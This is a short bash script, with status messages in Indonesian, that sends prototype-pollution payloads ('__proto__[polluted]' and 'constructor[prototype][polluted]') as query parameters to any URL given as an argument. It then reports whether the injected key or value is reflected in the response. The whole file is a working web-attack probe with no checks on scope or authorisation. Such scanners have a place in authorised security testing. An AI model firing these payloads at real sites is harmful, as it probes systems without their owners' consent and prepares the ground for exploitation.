#!/usr/bin/env bash
set +e
b=$(curl -sk --max-time 12 -G --data-urlencode "__proto__[polluted]=ota" \
  --data-urlencode "constructor[prototype][polluted]=ota" "$1")
echo "$b" | grep -q 'polluted' && echo "HIT __proto__ kebaca di respons"
echo "$b" | grep -q 'ota' && echo "STATE nilai tercermin"
